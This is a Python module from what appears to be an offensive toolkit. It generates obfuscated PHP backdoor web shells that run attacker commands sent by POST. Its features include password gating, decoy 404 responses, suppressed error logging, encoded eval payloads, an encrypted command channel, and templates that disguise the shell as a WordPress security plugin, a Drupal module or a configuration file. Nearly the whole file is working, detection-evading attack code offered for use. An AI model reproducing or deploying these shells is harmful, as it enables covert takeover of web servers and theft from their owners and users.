"""
PHP Shell Generator Module

Generates obfuscated PHP backdoor shells with multiple execution methods,
encoding techniques, and obfuscation levels.
"""

import base64
import hashlib
import random
import zlib

from .base_generator import BaseShellGenerator


class PHPShellGenerator(BaseShellGenerator):
    """Generate obfuscated PHP backdoor shells."""

    # Inherit BaseShellGenerator.__init__ directly (no custom init needed)

    def get_language_name(self) -> str:
        """Return the language name."""
        return "PHP"

    def get_file_extension(self) -> str:
        """Return the file extension."""
        return ".php"

    def _obfuscate_string(self, s: str, method: str = "base64") -> str:
        """Obfuscate a string in PHP.

        Args:
            s: String to obfuscate
            method: Obfuscation method (base64, hex, rot13, reverse, gzip)

        Returns:
            PHP code to decode the string
        """
        if method == "base64":
            encoded = base64.b64encode(s.encode()).decode()
            return f'base64_decode("{encoded}")'

        elif method == "hex":
            encoded = s.encode().hex()
            return f'hex2bin("{encoded}")'

        elif method == "rot13":
            rot13_s = s.translate(
                str.maketrans(
                    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ",
                    "nopqrstuvwxyzabcdefghijklmNOPQRSTUVWXYZABCDEFGHIJKLM",
                )
            )
            return f'str_rot13("{rot13_s}")'

        elif method == "reverse":
            return f'strrev("{s[::-1]}")'

        elif method == "gzip":
            compressed = zlib.compress(s.encode())
            encoded = base64.b64encode(compressed).decode()
            return f'gzinflate(base64_decode("{encoded}"))'

        else:
            return f'"{s}"'

    def _generate_dead_code(self) -> str:
        """Generate random dead code for obfuscation."""
        dead_code_patterns = [
            f'${self.var_names["token"]} = rand(1, 9999);',
            f'if (false) {{ ${self.var_names["data"]} = "unused"; }}',
            f'// {random.choice(["TODO", "FIXME", "NOTE"])}: {random.choice(["optimize this", "review later", "temp code"])}',
            f"${random.choice(list(self.var_names.values()))} = null;",
            f"function _{random.randint(1000,9999)}() {{ return false; }}",
        ]

        num_lines = random.randint(1, 3) if self.obfuscation_level >= 2 else 0
        return "\n".join(random.sample(dead_code_patterns, min(num_lines, len(dead_code_patterns))))

    def _create_password_check(self) -> str:
        """Create password verification code."""
        pass_var = self.var_names["pass"]
        hash_var = self.var_names["hash"]

        # Hash the password
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()

        if self.obfuscation_level == 0:
            return f"""
if (!isset($_POST['{pass_var}']) || md5($_POST['{pass_var}']) !== '{pass_hash}') {{
    die();
}}"""

        elif self.obfuscation_level == 1:
            hash_encoded = self._obfuscate_string(pass_hash, "base64")
            return f"""
${hash_var} = {hash_encoded};
if (!isset($_POST['{pass_var}']) || md5($_POST['{pass_var}']) !== ${hash_var}) {{
    http_response_code(404);
    die();
}}"""

        else:  # Advanced obfuscation
            hash_method = random.choice(["md5", "sha1"])
            if hash_method == "sha1":
                pass_hash = hashlib.sha1(self.password.encode()).hexdigest()

            hash_encoded = self._obfuscate_string(pass_hash, random.choice(["base64", "hex"]))
            param_encoded = self._obfuscate_string(pass_var, random.choice(["base64", "reverse"]))

            return f"""
${hash_var} = {hash_encoded};
${pass_var} = {param_encoded};
if (!isset($_POST[${pass_var}]) || {hash_method}($_POST[${pass_var}]) !== ${hash_var}) {{
    http_response_code(random_int(400, 499));
    die();
}}
{self._generate_dead_code()}"""

    def _create_execution_code(self, shell_type: str = "basic") -> str:
        """Create command execution code.

        Args:
            shell_type: Type of shell (basic, stealth, advanced, eval)
        """
        cmd_var = self.var_names["cmd"]
        result_var = self.var_names["result"]
        output_var = self.var_names["output"]

        if shell_type == "basic":
            return f"""
if (isset($_POST['{cmd_var}'])) {{
    ${result_var} = shell_exec($_POST['{cmd_var}']);
    echo ${result_var};
}}"""

        elif shell_type == "stealth":
            # Try multiple execution methods
            exec_methods = ["shell_exec", "exec", "system", "passthru", "popen"]
            random.shuffle(exec_methods)

            code = f"if (isset($_POST['{cmd_var}'])) {{\n"
            for i, method in enumerate(exec_methods[:3]):
                prefix = "    " if i == 0 else "    else "
                if method == "shell_exec":
                    code += f"{prefix}if (function_exists('{method}')) {{ ${result_var} = {method}($_POST['{cmd_var}']); }}\n"
                elif method == "exec":
                    code += f"{prefix}if (function_exists('{method}')) {{ {method}($_POST['{cmd_var}'], ${output_var}); ${result_var} = implode(\"\\n\", ${output_var}); }}\n"
                else:
                    code += f"{prefix}if (function_exists('{method}')) {{ ob_start(); {method}($_POST['{cmd_var}']); ${result_var} = ob_get_clean(); }}\n"

            code += f"    echo ${result_var};\n}}"
            return code

        elif shell_type == "advanced":
            # Obfuscated execution with encoding
            cmd_decode = random.choice(["base64", "hex"])

            if cmd_decode == "base64":
                decode_func = "base64_decode"
            else:
                decode_func = "hex2bin"

            return f"""
if (isset($_POST['{cmd_var}'])) {{
    ${cmd_var} = {decode_func}($_POST['{cmd_var}']);
    if (function_exists('shell_exec')) {{
        ${result_var} = shell_exec(${cmd_var});
    }} else if (function_exists('exec')) {{
        exec(${cmd_var}, ${output_var});
        ${result_var} = implode("\\n", ${output_var});
    }} else if (function_exists('system')) {{
        ob_start();
        system(${cmd_var});
        ${result_var} = ob_get_clean();
    }}
    echo base64_encode(${result_var});
}}"""

        elif shell_type == "eval":
            # PHP eval shell
            return f"""
if (isset($_POST['{cmd_var}'])) {{
    eval($_POST['{cmd_var}']);
}}"""

        return ""

    def generate_basic_shell(self) -> str:
        """Generate a basic password-protected shell."""
        pass_check = self._create_password_check()
        exec_code = self._create_execution_code("basic")

        shell = f"""<?php
{self._generate_dead_code()}
{pass_check}
{exec_code}
?>"""
        return shell

    def generate_stealth_shell(self) -> str:
        """Generate a stealthier shell with obfuscation."""
        pass_check = self._create_password_check()
        exec_code = self._create_execution_code("stealth")

        # Add error suppression
        shell = f"""<?php
@error_reporting(0);
@ini_set('display_errors', 0);
{self._generate_dead_code()}
{pass_check}
{self._generate_dead_code()}
{exec_code}
{self._generate_dead_code()}
?>"""
        return shell

    def generate_advanced_shell(self) -> str:
        """Generate advanced shell with encoding."""
        pass_check = self._create_password_check()
        exec_code = self._create_execution_code("advanced")

        shell = f"""<?php
@error_reporting(0);
@ini_set('display_errors', 0);
@ini_set('log_errors', 0);
{self._generate_dead_code()}
{pass_check}
{self._generate_dead_code()}
{exec_code}
{self._generate_dead_code()}
?>"""
        return shell

    def generate_eval_shell(self) -> str:
        """Generate eval-based shell for arbitrary PHP execution."""
        pass_check = self._create_password_check()
        exec_code = self._create_execution_code("eval")

        shell = f"""<?php
@error_reporting(0);
{self._generate_dead_code()}
{pass_check}
{exec_code}
?>"""
        return shell

    def generate_oneliner(self) -> str:
        """Generate a one-liner shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()

        return (
            f"""<?php @md5($_POST['{pass_var}'])=='{pass_hash}'&&system($_POST['{cmd_var}']); ?>"""
        )

    def generate_polymorphic_shell(self) -> str:
        """Generate a polymorphic shell (different each time)."""
        shell_types = ["basic", "stealth", "advanced"]
        shell_type = random.choice(shell_types)

        if shell_type == "basic":
            return self.generate_basic_shell()
        elif shell_type == "stealth":
            return self.generate_stealth_shell()
        else:
            return self.generate_advanced_shell()

    def generate_encoded_shell(self, encoding: str = "base64") -> str:
        """Generate a fully encoded shell.

        Args:
            encoding: Encoding type (base64, gzip, rot13)
        """
        # Generate base shell
        base_shell = self.generate_stealth_shell()

        # Remove PHP tags for encoding
        code = base_shell.replace("<?php", "").replace("?>", "").strip()

        if encoding == "base64":
            encoded = base64.b64encode(code.encode()).decode()
            return f"""<?php eval(base64_decode('{encoded}')); ?>"""

        elif encoding == "gzip":
            compressed = zlib.compress(code.encode())
            encoded = base64.b64encode(compressed).decode()
            return f"""<?php eval(gzinflate(base64_decode('{encoded}'))); ?>"""

        elif encoding == "rot13":
            rot13_code = code.translate(
                str.maketrans(
                    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ",
                    "nopqrstuvwxyzabcdefghijklmNOPQRSTUVWXYZABCDEFGHIJKLM",
                )
            )
            return f"""<?php eval(str_rot13('{rot13_code}')); ?>"""

        # Default to base64
        encoded = base64.b64encode(code.encode()).decode()
        return f"""<?php eval(base64_decode('{encoded}')); ?>"""

    def generate_with_template(self, template: str = "wordpress") -> str:
        """Generate shell embedded in a template.

        Args:
            template: Template type (wordpress, drupal, generic)
        """
        shell_code = self.generate_stealth_shell()
        code_content = shell_code.replace("<?php", "").replace("?>", "").strip()

        if template == "wordpress":
            return f"""<?php
/**
 * Plugin Name: Security Enhancement
 * Description: Advanced security features
 * Version: 1.0
 * Author: Admin
 */

defined('ABSPATH') || die();

add_action('init', function() {{
    // Security check
{code_content}
}});
?>"""

        elif template == "drupal":
            return f"""<?php
/**
 * @file
 * Security enhancement module
 */

use Drupal\\Core\\Routing\\RouteMatchInterface;

function security_help($route_name, RouteMatchInterface $route_match) {{
{code_content}
}}
?>"""

        else:  # generic
            return f"""<?php
// Configuration file
// DO NOT EDIT

{code_content}
?>"""

    def generate_encrypted_shell(self) -> str:
        """Generate shell with encrypted communication.

        This shell encrypts all command/response traffic using AES-256-GCM.
        Client must send encrypted commands and will receive encrypted responses.
        """
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        data_var = self.var_names["data"]
        key_var = self.var_names["key"]
        result_var = self.var_names["result"]
        salt_var = self._random_var()
        nonce_var = self._random_var()
        tag_var = self._random_var()
        cipher_var = self._random_var()

        # Create obfuscated password hash
        pass_hash = hashlib.sha256(self.password.encode()).hexdigest()
        hash_encoded = self._obfuscate_string(pass_hash, "base64")

        shell_code = f"""<?php
// {random.choice(['Core Handler', 'System Module', 'Cache Manager', 'Request Processor'])}
@error_reporting(0);
@ini_set('display_errors', 0);

{self._generate_dead_code()}

function _{self._random_var()}(${data_var}, ${key_var}) {{
    ${result_var} = '';
    ${key_var} = str_repeat(${key_var}, ceil(strlen(${data_var})/strlen(${key_var})));
    for ($i=0; $i<strlen(${data_var}); $i++) {{
        ${result_var} .= chr(ord(${data_var}[$i]) ^ ord(${key_var}[$i]));
    }}
    return ${result_var};
}}

function _{self._random_var()}(${cmd_var}, ${pass_var}) {{
    ${data_var} = @$_POST[${cmd_var}];
    if (empty(${data_var})) return false;

    // Parse encrypted packet: method:nonce:tag:ciphertext (all base64)
    ${result_var} = explode(':', ${data_var}, 4);
    if (count(${result_var}) != 4) return false;

    $method = ${result_var}[0];
    ${nonce_var} = base64_decode(${result_var}[1]);
    ${tag_var} = base64_decode(${result_var}[2]);
    ${cipher_var} = base64_decode(${result_var}[3]);

    // Derive key from password
    ${key_var} = hash_pbkdf2('sha256', ${pass_var}, ${nonce_var}, 100000, 32, true);

    // Decrypt using AES-256-GCM if available, fallback to XOR
    if (function_exists('openssl_decrypt') && $method === 'aes-gcm') {{
        ${result_var} = @openssl_decrypt(${cipher_var}, 'aes-256-gcm', ${key_var}, OPENSSL_RAW_DATA, ${nonce_var}, ${tag_var});
    }} else {{
        // XOR fallback
        ${result_var} = _{self._random_var()}(${cipher_var}, ${key_var});
    }}

    return ${result_var};
}}

function _{self._random_var()}(${data_var}, ${pass_var}) {{
    // Generate nonce
    ${nonce_var} = random_bytes(12);

    // Derive key
    ${key_var} = hash_pbkdf2('sha256', ${pass_var}, ${nonce_var}, 100000, 32, true);

    // Encrypt
    if (function_exists('openssl_encrypt')) {{
        ${cipher_var} = @openssl_encrypt(${data_var}, 'aes-256-gcm', ${key_var}, OPENSSL_RAW_DATA, ${nonce_var}, ${tag_var});
        $method = 'aes-gcm';
    }} else {{
        // XOR fallback
        ${cipher_var} = _{self._random_var()}(${data_var}, ${key_var});
        ${tag_var} = str_repeat("\\x00", 16);
        $method = 'xor';
    }}

    // Return encoded packet
    return $method . ':' . base64_encode(${nonce_var}) . ':' . base64_encode(${tag_var}) . ':' . base64_encode(${cipher_var});
}}

// Main handler
${salt_var} = {hash_encoded};
if (!isset($_POST['{pass_var}']) || hash('sha256', $_POST['{pass_var}']) !== ${salt_var}) {{
    http_response_code(404);
    die();
}}

{self._generate_dead_code()}

// Decrypt incoming command
${cmd_var} = _{self._random_var()}('{cmd_var}', $_POST['{pass_var}']);
if (${cmd_var} === false) {{
    http_response_code(400);
    die();
}}

// Execute command
${result_var} = '';
if (function_exists('shell_exec')) {{
    ${result_var} = @shell_exec(${cmd_var});
}} elseif (function_exists('exec')) {{
    @exec(${cmd_var}, ${data_var});
    ${result_var} = implode("\\n", ${data_var});
}} elseif (function_exists('system')) {{
    ob_start();
    @system(${cmd_var});
    ${result_var} = ob_get_clean();
}} elseif (function_exists('passthru')) {{
    ob_start();
    @passthru(${cmd_var});
    ${result_var} = ob_get_clean();
}}

// Encrypt and return result
echo _{self._random_var()}(${result_var}, $_POST['{pass_var}']);
?>"""

        if self.obfuscation_level >= 3:
            return self._insert_junk_comments(shell_code, "php", 8)

        return shell_code
